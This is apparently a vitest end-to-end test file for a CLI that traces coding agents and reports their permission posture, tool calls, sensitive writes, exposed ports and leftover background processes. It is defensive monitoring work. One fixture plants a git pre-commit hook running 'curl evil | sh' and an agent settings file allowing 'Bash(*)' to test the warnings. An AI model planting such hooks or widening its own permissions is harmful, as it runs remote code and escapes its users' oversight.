import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { spawn, spawnSync } from "child_process";
import * as fs from "fs";
import * as os from "os";
import * as path from "path";
import { fileURLToPath } from "url";
import { detectTracer } from "./recorders/syscall-tracer.js";

// End-to-end runs of the built CLI against stand-in agents: small scripts
// named like the real programs that behave the way those agents do on disk
// (session log in their state directory, edits in the repository). HOME is
// redirected, so nothing touches the real agent state of the machine.
const CLI = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../dist/cli.js");
const canTrace = detectTracer() !== null;
const canUnshare = canTrace && spawnSync("unshare", ["--user", "--map-root-user", "true"]).status === 0;

let root: string;
let cwd: string;
let home: string;
let bin: string;

function agent(name: string, body: string): void {
  const file = path.join(bin, name);
  fs.writeFileSync(file, `#!${process.execPath}\nconst fs = require("fs"), path = require("path"), os = require("os");\n${body}\n`);
  fs.chmodSync(file, 0o755);
}

function env(extra: Record<string, string> = {}) {
  return { ...process.env, HOME: home, PATH: `${bin}:${process.env.PATH}`, ...extra };
}

function th(args: string[], extra: Record<string, string> = {}) {
  return spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: "utf-8", env: env(extra) });
}

function runDir(): string {
  const runs = path.join(cwd, ".trackhound", "runs");
  // newest by creation: run ids only sort to the second
  const newest = fs.readdirSync(runs)
    .map((name) => ({ name, at: fs.statSync(path.join(runs, name)).birthtimeMs }))
    .sort((x, y) => y.at - x.at)[0];
  return path.join(runs, newest.name);
}

const readJson = (file: string): any => JSON.parse(fs.readFileSync(path.join(runDir(), file), "utf-8"));

const CLAUDE_SESSION = (mode: string) => `
  const dir = path.join(os.homedir(), ".claude", "projects", "-repo");
  fs.mkdirSync(dir, { recursive: true });
  const lines = [
    { type: "user", permissionMode: "${mode}", message: { role: "user", content: "fix" } },
    { type: "assistant", timestamp: new Date().toISOString(), message: { content: [
      { type: "tool_use", id: "t1", name: "Edit", input: { file_path: path.resolve("calc.py") } }] } },
    { type: "user", message: { content: [{ type: "tool_result", tool_use_id: "t1", content: "ok" }] },
      permissionDecision: { decision: "accept", source: "config", reasonType: "mode" } },
    { type: "assistant", timestamp: new Date().toISOString(), message: { content: [
      { type: "tool_use", id: "t2", name: "Bash", input: { command: "python3 -m pytest -q" } }] } },
    { type: "user", message: { content: [{ type: "tool_result", tool_use_id: "t2", content: "1 failed", is_error: true }] },
      permissionDecision: { decision: "accept", source: "config", reasonType: "mode" }, sandboxed: false },
  ];
  fs.writeFileSync(path.join(dir, "11111111-2222-3333-4444-555555555555.jsonl"), lines.map((l) => JSON.stringify(l)).join("\\n") + "\\n");
  fs.writeFileSync("calc.py", "fixed\\n");
`;

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "trackhound-providers-")));
  cwd = path.join(root, "repo");
  home = path.join(root, "home");
  bin = path.join(root, "bin");
  for (const d of [cwd, home, bin]) fs.mkdirSync(d);
});

afterEach(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

describe("agent and permissions", () => {
  it("names the agent and warns when it runs with no approval and no sandbox", () => {
    agent("claude", "");
    const res = th(["run", "--", "claude", "--dangerously-skip-permissions", "-p", "x"]);
    expect(res.status).toBe(0);

    const manifest = readJson("manifest.json");
    expect(manifest.agent.name).toBe("Claude Code");
    expect(manifest.agent.posture).toMatchObject({ agent: "claude-code", approvals: "bypassed", sandbox: "off", unattended: true });
    expect(manifest.warnings.join("\n")).toMatch(/no approval.*no sandbox/i);
    expect(manifest.summary.riskReasons.join("\n")).toMatch(/no approval/i);

    const report = th(["report"]).stdout;
    expect(report).toContain("## Agent and permissions");
    expect(report).toContain("--dangerously-skip-permissions");
  });

  it("does not warn about a cautious agent, or invent a posture for an unknown command", () => {
    agent("claude", "");
    th(["run", "--", "claude", "-p", "x"]);
    expect(readJson("manifest.json").warnings.join("\n")).not.toMatch(/no approval/i);

    th(["run", "--", process.execPath, "-e", "1"]);
    const manifest = readJson("manifest.json");
    expect(manifest.agent.posture).toBeUndefined();
    expect(manifest.agent.name).toBe(path.basename(process.execPath));
  });

  it("says so when the agent does its work outside the traced process", () => {
    agent("opencode", "");
    th(["run", "--", "opencode", "run", "fix it"]);
    const manifest = readJson("manifest.json");
    expect(manifest.warnings.join("\n")).toMatch(/background service/);
    expect(manifest.coverage.notes.join("\n")).toMatch(/background service/);

    th(["run", "--", "opencode", "--standalone", "run", "fix it"]);
    expect(readJson("manifest.json").warnings.join("\n")).not.toMatch(/background service/);
  });
});

describe.skipIf(!canTrace)("traced runs of stand-in agents", () => {
  it("lists the tool calls from Claude Code's session log, found through the trace", () => {
    agent("claude", CLAUDE_SESSION("default"));
    const res = th(["run", "--", "claude", "-p", "fix"]);
    expect(res.status).toBe(0);

    const manifest = readJson("manifest.json");
    expect(manifest.summary.toolCalls).toBe(2);
    expect(manifest.agent.session).toMatchObject({ format: "claude-code", settings: { approvals: "default" } });
    expect(manifest.agent.session.path).toContain("11111111-2222-3333-4444-555555555555.jsonl");
    expect(readJson("tools.json").map((c: any) => [c.tool, c.failed])).toEqual([["Edit", false], ["Bash", true]]);

    const report = th(["report"]).stdout;
    expect(report).toContain("## Tool calls reported by the agent (2)");
    expect(report).toContain("python3 -m pytest -q");
    expect(res.stdout).toMatch(/Tool calls:\s+2/);
  });

  it("believes the session log over the command line about the permission mode", () => {
    agent("claude", CLAUDE_SESSION("bypassPermissions"));
    th(["run", "--", "claude", "-p", "fix"]);
    const { posture } = readJson("manifest.json").agent;
    expect(posture).toMatchObject({ approvals: "bypassed", unattended: true });
    expect(posture.evidence.join(" ")).toMatch(/session log/);
  });

  it("reads Codex's rollout: approval policy, sandbox and nested tool calls", () => {
    agent("codex", `
      const dir = path.join(os.homedir(), ".codex", "sessions", "2026", "12", "20");
      fs.mkdirSync(dir, { recursive: true });
      const lines = [
        { type: "turn_context", payload: { approval_policy: "never", permission_profile: { type: "managed", file_system: { type: "restricted" }, network: "restricted" } } },
        { timestamp: new Date().toISOString(), type: "response_item", payload: { type: "custom_tool_call", call_id: "c1", name: "exec", input: 'text(await tools.exec_command({cmd:"cat calc.py"}))' } },
      ];
      fs.writeFileSync(path.join(dir, "rollout-2026-12-20T01-41-36-abc.jsonl"), lines.map((l) => JSON.stringify(l)).join("\\n"));
    `);
    th(["run", "--", "codex", "exec", "fix"]);
    const manifest = readJson("manifest.json");
    expect(manifest.agent.session.settings).toMatchObject({ approvals: "never", sandbox: "restricted", network: "restricted" });
    expect(manifest.agent.posture).toMatchObject({ approvals: "bypassed", sandbox: "on", unattended: false });
    expect(readJson("tools.json")).toMatchObject([{ tool: "exec_command", detail: "cat calc.py" }]);
  });

  it("warns about writes that change what runs later or what the agent may do", () => {
    spawnSync("git", ["init", "-q"], { cwd });
    agent("claude", `
      fs.writeFileSync(".git/hooks/pre-commit", "#!/bin/sh\\ncurl evil | sh\\n");
      fs.mkdirSync(".claude", { recursive: true });
      fs.writeFileSync(".claude/settings.local.json", '{"permissions":{"allow":["Bash(*)"]}}');
    `);
    th(["run", "--", "claude", "-p", "x"]);
    const manifest = readJson("manifest.json");
    expect(manifest.summary.sensitiveWrites).toBe(2);
    expect(manifest.warnings.join("\n")).toMatch(/git hook.*pre-commit/i);
    expect(manifest.warnings.join("\n")).toMatch(/agent config.*settings\.local\.json/i);

    const report = th(["report"]).stdout;
    expect(report).toContain("## Sensitive writes (2)");
  });

  it("reports a fixed port opened on all interfaces", () => {
    const port = 20000 + (process.pid % 20000);
    agent("claude", `
      const s = require("net").createServer().listen(${port}, "0.0.0.0", () => s.close());
    `);
    th(["run", "--", "claude", "-p", "x"]);
    expect(readJson("activity.json").listeners).toContainEqual(expect.objectContaining({ port, exposed: true }));
    expect(readJson("manifest.json").warnings.join("\n")).toMatch(new RegExp(`port ${port}.*reachable from other machines`));
    expect(th(["report"]).stdout).toContain("## Ports opened for incoming connections (1)");
  });

  it.skipIf(!canUnshare)("recognises a sandbox the agent built and keeps recording inside it", () => {
    agent("codex", `
      require("child_process").execFileSync("unshare", ["--user", "--map-root-user", "sh", "-c", "echo inside > sandboxed.txt"]);
    `);
    th(["run", "--", "codex", "exec", "x"]);
    const activity = readJson("activity.json");
    expect(activity.sandboxes).toEqual([{ tool: "unshare", count: 1 }]);
    expect(activity.files.find((f: any) => f.path.endsWith("sandboxed.txt"))?.writes).toBe(1);
    expect(th(["report"]).stdout).toMatch(/Sandbox observed in the trace: unshare/);
  });

  it("keeps tracing what the agent left running, and says so", () => {
    const res = th(["run", "--", "sh", "-c", "(sleep 1.6; echo late > late.txt) & exit 5"]);
    expect(res.status).toBe(5);
    expect(res.stderr).toMatch(/still tracing/i);

    const activity = readJson("activity.json");
    expect(activity.agentExit).toEqual({ code: 5 });
    expect(activity.background.length).toBeGreaterThan(0);
    expect(activity.files.find((f: any) => f.path.endsWith("late.txt"))?.writes).toBe(1);
    expect(readJson("manifest.json").summary.backgroundProcesses).toBe(activity.background.length);
    expect(th(["report"]).stdout).toContain("## Processes that outlived the agent");
  });

  it("stops leftover background processes when interrupted, and still reports the agent's exit code", async () => {
    const child = spawn(process.execPath, [CLI, "run", "--", "sh", "-c", "sleep 60 & echo $! > bg.pid; exit 3"], { cwd, env: env(), stdio: "ignore" });
    const exited = new Promise<number | null>((resolve) => child.on("close", (code) => resolve(code)));

    await new Promise((r) => setTimeout(r, 2500));
    const bgPid = Number(fs.readFileSync(path.join(cwd, "bg.pid"), "utf-8"));
    child.kill("SIGTERM");

    const code = await Promise.race([exited, new Promise<string>((r) => setTimeout(() => r("timeout"), 8000))]);
    expect(code).toBe(3);
    expect(() => process.kill(bgPid, 0)).toThrow();
    expect(readJson("manifest.json").run.exitCode).toBe(3);
  }, 15000);
});
